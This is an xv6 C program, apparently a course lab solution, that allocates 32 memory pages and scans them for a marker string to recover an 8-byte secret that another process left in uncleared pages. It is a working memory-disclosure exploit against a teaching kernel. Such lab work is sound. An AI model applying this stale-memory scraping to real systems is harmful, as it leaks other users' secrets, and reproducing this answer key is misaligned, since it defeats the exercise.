#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

int main(int argc, char *argv[])
{
  // 定义密钥前的“签名”字符串，长度为 32 字节
  char *signature = "very very secret pw is: ";

  // 1. 模仿 secret.c，申请 32 个内存页，以提高获取到“脏页”的概率
  char *mem = sbrk(PGSIZE * 32);
  if (mem == (char *)-1)
  {
    fprintf(2, "sbrk failed\n");
    exit(1);
  }

  // 2. 遍历申请到的整个内存空间，寻找签名
  // 搜索范围到 mem + PGSIZE * 32 - 32 即可，防止 memcmp 越界
  for (char *p = mem; p < mem + PGSIZE * 32 - 32; p++)
  {
    // 3. 使用 memcmp 比较内存中的数据和签名是否一致
    if (memcmp(p, signature, 24) == 0)
    {
      // 4. 如果找到签名，那么签名后面的 8 个字节就是密钥
      // 将其写入文件描述符 2
      write(2, p + 24, 8);

      // 任务完成，成功退出
      exit(0);
    }
  }

  // 如果遍历完所有内存都没有找到，则说明攻击失败，异常退出
  fprintf(2, "secret not found\n");
  exit(1);
}